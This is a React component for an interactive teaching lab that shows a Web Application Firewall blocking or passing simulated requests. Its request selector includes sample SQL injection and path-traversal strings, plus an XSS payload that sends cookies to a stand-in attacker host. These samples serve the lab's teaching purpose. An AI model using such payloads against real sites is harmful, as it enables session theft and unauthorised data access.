import React, { useCallback, useState, useRef, useEffect } from 'react';
import ReactFlow, { Background, useNodesState, useEdgesState } from 'reactflow';
import 'reactflow/dist/style.css';
import { SharedNodeTypes, SharedEdgeTypes } from '../components/flow';
import { ClientTabs, TerminalLog } from '../components/SharedUI';
import {
  Shield,
  ShieldAlert,
  ShieldCheck,
  Play,
  RotateCcw,
  AlertTriangle,
  Eye,
  EyeOff,
  Server,
  Terminal,
  Lock,
} from 'lucide-react';

const initialNodes = [
  {
    id: 'client',
    type: 'client',
    data: { label: 'Web Client App', status: 'Idle', color: '#22d3ee' },
    position: { x: 40, y: 190 },
  },
  {
    id: 'waf',
    type: 'proxy',
    data: {
      label: 'Cloud WAF Shield',
      subLabel: 'Layer 7 Inspection',
      color: '#10b981',
      size: 100,
    },
    position: { x: 260, y: 190 },
  },
  {
    id: 'server',
    type: 'server',
    data: { label: 'Application Server', subLabel: 'Port 80/8080', color: '#3b82f6' },
    position: { x: 500, y: 190 },
  },
];

const initialEdges = [
  {
    id: 'e-c-w',
    source: 'client',
    target: 'waf',
    type: 'packetEdge',
    data: { color: '#22d3ee', packets: [] },
  },
  {
    id: 'e-w-s',
    source: 'waf',
    target: 'server',
    type: 'packetEdge',
    data: { color: '#10b981', packets: [] },
  },
];

export default function WafFilteringLab() {
  const [nodes, setNodes, onNodesChange] = useNodesState(initialNodes);
  const [edges, setEdges, onEdgesChange] = useEdgesState(initialEdges);

  const [isWafEnabled, setIsWafEnabled] = useState(true);
  const [selectedAttack, setSelectedAttack] = useState('SAFE'); // 'SAFE' | 'SQLI' | 'XSS' | 'TRAVERSAL'
  const [isRunning, setIsRunning] = useState(false);
  const [serverCompromised, setServerCompromised] = useState(false);

  const [logs, setLogs] = useState([
    {
      id: 'init',
      text: 'Web Application Firewall (WAF) Lab online. Configure WAF and dispatch test requests.',
      type: 'system',
      timestamp: new Date().toLocaleTimeString(),
    },
  ]);

  const packetsRef = useRef([]);
  const requestRef = useRef();
  const packetIdCounter = useRef(0);

  const addLog = useCallback((text, type = 'info') => {
    const timestamp = new Date().toLocaleTimeString([], {
      hour: '2-digit',
      minute: '2-digit',
      second: '2-digit',
    });
    setLogs((prev) =>
      [{ id: Date.now() + Math.random().toString(), text, type, timestamp }, ...prev].slice(0, 50)
    );
  }, []);

  const animate = useCallback(() => {
    let stateChanged = false;
    const activePackets = [];

    for (let i = 0; i < packetsRef.current.length; i++) {
      const p = packetsRef.current[i];
      p.progress += p.speed || 0.022;

      if (p.progress >= 1) {
        stateChanged = true;
        if (p.onComplete) p.onComplete();
      } else {
        activePackets.push(p);
      }
    }

    packetsRef.current = activePackets;

    if (activePackets.length > 0 || stateChanged) {
      setEdges((eds) =>
        eds.map((edge) => {
          const edgePackets = activePackets.filter((p) => p.edgeId === edge.id);
          return { ...edge, data: { ...edge.data, packets: edgePackets } };
        })
      );
    }

    requestRef.current = requestAnimationFrame(animate);
  }, [setEdges]);

  useEffect(() => {
    requestRef.current = requestAnimationFrame(animate);
    return () => cancelAnimationFrame(requestRef.current);
  }, [animate]);

  const pushPacket = useCallback(
    (edgeId, color, reverse = false, onComplete = null, label = '', speed = 0.022) => {
      packetsRef.current.push({
        id: packetIdCounter.current++,
        edgeId,
        progress: 0,
        color,
        reverse,
        onComplete,
        label,
        speed,
      });
    },
    []
  );

  const updateNodeData = (nodeId, newData) => {
    setNodes((nds) =>
      nds.map((n) => (n.id === nodeId ? { ...n, data: { ...n.data, ...newData } } : n))
    );
  };

  useEffect(() => {
    // Dynamic updates of node labels based on state
    updateNodeData('waf', {
      subLabel: isWafEnabled ? 'Active Filtering' : 'Bypassed (Danger)',
      color: isWafEnabled ? '#10b981' : '#f43f5e',
    });
  }, [isWafEnabled]);

  const getRequestPayload = () => {
    switch (selectedAttack) {
      case 'SQLI':
        return "GET /users?id=1' OR '1'='1";
      case 'XSS':
        return "POST /comment payload=<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>";
      case 'TRAVERSAL':
        return 'GET /download?file=../../../../etc/passwd';
      default:
        return 'GET /index.html HTTP/1.1';
    }
  };

  const handleDispatch = () => {
    if (isRunning) return;
    setIsRunning(false);

    const payload = getRequestPayload();
    addLog(`Client sent request: "${payload}"`, 'info');
    updateNodeData('client', { status: 'Sending payload...' });

    // Client -> WAF
    pushPacket(
      'e-c-w',
      selectedAttack === 'SAFE' ? '#22d3ee' : '#f59e0b',
      false,
      () => {
        updateNodeData('client', { status: 'Waiting response...' });
        updateNodeData('waf', { status: 'Analyzing packet...' });

        if (isWafEnabled) {
          setTimeout(() => {
            if (selectedAttack !== 'SAFE') {
              // Blocked by WAF!
              let violationText = '';
              if (selectedAttack === 'SQLI') violationText = 'Rule-1042 (SQL Injection Signature)';
              if (selectedAttack === 'XSS')
                violationText = 'Rule-2051 (Cross-Site Scripting Tag detected)';
              if (selectedAttack === 'TRAVERSAL')
                violationText = 'Rule-3008 (Directory Traversal Pattern)';

              addLog(
                `WAF VIOLATION: Attack payload matched ${violationText}. Blocking request!`,
                'error'
              );
              updateNodeData('waf', { status: 'BLOCKED (403)' });

              // Bounce back as failure
              pushPacket(
                'e-c-w',
                '#ef4444',
                true,
                () => {
                  updateNodeData('client', { status: 'HTTP 403 Forbidden' });
                  updateNodeData('waf', { status: 'Idle' });
                  setIsRunning(false);
                },
                '403 BLOCK',
                0.025
              );
            } else {
              // Passed safe request
              addLog(
                'WAF Check: Passed. Routing payload downstream to application layer.',
                'success'
              );
              updateNodeData('waf', { status: 'Allowed OK' });

              // WAF -> Server
              pushPacket(
                'e-w-s',
                '#10b981',
                false,
                () => {
                  updateNodeData('server', { status: 'Processing safe request...' });
                  setTimeout(() => {
                    updateNodeData('server', { status: 'Idle' });
                    updateNodeData('client', { status: 'Idle' });
                    updateNodeData('waf', { status: 'Idle' });
                    setIsRunning(false);
                  }, 600);
                },
                '200 OK',
                0.025
              );
            }
          }, 1200);
        } else {
          // WAF Bypassed
          setTimeout(() => {
            addLog('WARNING: WAF Bypassed. Direct unfiltered payload routed to server!', 'error');
            updateNodeData('waf', { status: 'BYPASSED' });

            // WAF -> Server
            pushPacket(
              'e-w-s',
              '#ef4444',
              false,
              () => {
                if (selectedAttack !== 'SAFE') {
                  setServerCompromised(true);
                  addLog(
                    `CRITICAL: Server exploited! Malicious query executed directly on system. Server compromised!`,
                    'error'
                  );
                  updateNodeData('server', {
                    status: 'COMPROMISED!',
                    color: '#ef4444',
                    subLabel: 'Vulnerable State',
                  });
                } else {
                  updateNodeData('server', { status: 'Processing safe request...' });
                }

                setTimeout(() => {
                  updateNodeData('client', { status: 'Idle' });
                  updateNodeData('waf', { status: 'Idle' });
                  setIsRunning(false);
                }, 1000);
              },
              'ATTACK PAYLOAD',
              0.025
            );
          }, 1000);
        }
      },
      'GET REQ',
      0.025
    );
  };

  const handleReset = () => {
    packetsRef.current = [];
    setNodes(initialNodes);
    setEdges(initialEdges);
    setServerCompromised(false);
    setLogs([
      {
        id: 'reset',
        text: 'WAF simulation reset. Choose scenario to simulate.',
        type: 'system',
        timestamp: new Date().toLocaleTimeString(),
      },
    ]);
    setIsRunning(false);
  };

  return (
    <div className="w-full h-full flex-1 min-h-0 sb-canvas font-sans overflow-hidden relative flex flex-col md:flex-row">
      {/* 1. Canvas Area */}
      <div className="relative order-2 md:order-1 h-[40vh] shrink-0 md:flex-1 md:h-full">
        <ReactFlow
          nodes={nodes}
          edges={edges}
          nodeTypes={SharedNodeTypes}
          edgeTypes={SharedEdgeTypes}
          onNodesChange={onNodesChange}
          onEdgesChange={onEdgesChange}
          fitView
          fitViewOptions={{ padding: 0.2 }}
          className="sb-canvas"
          nodesDraggable={true}
          zoomOnScroll={true}
          panOnDrag={true}
        >
          <Background gap={22} size={1.25} color="var(--sb-grid-dot)" />
        </ReactFlow>

        {/* Diagnostic Visual Indicator */}
        <div className="absolute top-4 left-4 sb-hud-overlay border border-[var(--sb-border)] rounded p-3 text-xs space-y-1.5 z-10 font-mono">
          <div className="text-[var(--sb-accent-ink)] font-bold uppercase tracking-wider text-[10px] mb-1">
            WAF Firewall Status
          </div>
          <div className="flex items-center gap-2">
            <span
              className={`w-2.5 h-2.5 rounded-full inline-block ${isWafEnabled ? 'bg-[#10b981]' : 'bg-[#ef4444]'}`}
            />
            <span className="text-slate-300">
              WAF: {isWafEnabled ? 'ACTIVE (Strict Filter)' : 'DISABLED (Bypassed)'}
            </span>
          </div>
          {serverCompromised && (
            <div className="flex items-center gap-2 text-red-500 font-bold animate-bounce">
              <AlertTriangle size={14} />
              <span>SERVER COMPROMISED!</span>
            </div>
          )}
        </div>
      </div>

      {/* 2. Educational Info Panel (Takes style of right sidebar in AI engineering pages) */}
      <div className="w-full md:w-[450px] bg-[var(--sb-panel)] border-b md:border-b-0 md:border-l border-[var(--sb-border)] p-6 flex flex-col order-1 md:order-2 z-10 flex-1 min-h-0 md:flex-none md:shrink-0 md:h-full overflow-y-auto custom-scrollbar [&>*]:shrink-0">
        <h2 className="text-2xl font-semibold text-[var(--sb-ink)] tracking-tight mb-1 flex items-center gap-2">
          <Lock className="text-[var(--sb-accent-ink)]" size={24} /> WAF Traffic Filtering
        </h2>
        <p className="text-[10px] font-mono tracking-widest text-[var(--sb-ink-muted)] uppercase font-semibold mb-4">
          CONCEPT: WEB APPLICATION FIREWALL
        </p>

        <p className="text-[12px] text-slate-400 mb-6 leading-relaxed">
          Traditional packet firewalls inspect Layers 3 and 4 (IPs and Ports). However, modern web
          attacks target application logic inside the HTTP payload itself. A{' '}
          <strong>Web Application Firewall (WAF)</strong> sits at Layer 7, scanning HTTP headers,
          cookies, query parameters, and POST bodies against a dictionary of signatures to block SQL
          Injection, Cross-Site Scripting (XSS), and file path exploits before they ever reach your
          servers.
        </p>

        {/* Control Section */}
        <div className="space-y-4 mb-6">
          <div className="p-4 rounded-xl border border-slate-800 bg-slate-900/50 space-y-3">
            <h4 className="font-bold text-xs text-[var(--sb-ink)] uppercase tracking-wide">
              1. Select Request Type
            </h4>
            <div className="space-y-2">
              <ClientTabs
                tabs={[
                  { id: 'SAFE', label: 'Safe Request' },
                  { id: 'SQLI', label: 'SQL Injection' },
                ]}
                activeTab={selectedAttack}
                onTabChange={(tab) => !isRunning && setSelectedAttack(tab)}
              />
              <ClientTabs
                tabs={[
                  { id: 'XSS', label: 'XSS Attack' },
                  { id: 'TRAVERSAL', label: 'Path Traversal' },
                ]}
                activeTab={selectedAttack}
                onTabChange={(tab) => !isRunning && setSelectedAttack(tab)}
              />
            </div>

            <div className="sb-canvas p-2.5 border border-slate-800 rounded font-mono text-[10px] text-slate-400 select-none overflow-x-auto whitespace-pre">
              {getRequestPayload()}
            </div>
          </div>

          <div className="p-4 rounded-xl border border-slate-800 bg-slate-900/50 space-y-3">
            <h4 className="font-bold text-xs text-[var(--sb-ink)] uppercase tracking-wide">
              2. Security Toggle
            </h4>
            <div className="flex items-center justify-between bg-slate-950 p-2.5 rounded border border-slate-800">
              <div className="flex items-center gap-2">
                {isWafEnabled ? (
                  <ShieldCheck className="text-emerald-400" size={18} />
                ) : (
                  <ShieldAlert className="text-red-500" size={18} />
                )}
                <span className="text-xs font-mono text-slate-300">WAF Active Shielding</span>
              </div>
              <button
                onClick={() => setIsWafEnabled(!isWafEnabled)}
                disabled={isRunning}
                className={`px-3 py-1 text-[10px] font-mono font-bold rounded uppercase cursor-pointer ${
                  isWafEnabled
                    ? 'bg-emerald-500/20 text-emerald-400 border border-emerald-500/50'
                    : 'bg-red-500/20 text-red-500 border border-red-500/50'
                }`}
              >
                {isWafEnabled ? 'Enabled' : 'Bypassed'}
              </button>
            </div>
          </div>

          <div className="p-4 rounded-xl border border-slate-800 bg-slate-900/50 flex gap-2">
            <button
              onClick={handleDispatch}
              disabled={isRunning}
              className="flex-1 sb-btn-primary py-2 px-1 rounded text-xs flex items-center justify-center gap-1.5 disabled:opacity-50 transition-colors cursor-pointer"
            >
              <Play size={12} /> Dispatch Request
            </button>
            <button
              onClick={handleReset}
              className="border border-slate-700 hover:bg-slate-800 text-slate-400 font-bold py-2 px-4 rounded text-xs transition-all cursor-pointer"
            >
              Reset
            </button>
          </div>
        </div>

        {/* Live Event Logging */}
        <div className="flex-1 min-h-[150px]">
          <TerminalLog logs={logs} onClear={() => setLogs([])} maxH="h-44" />
        </div>
      </div>
    </div>
  );
}
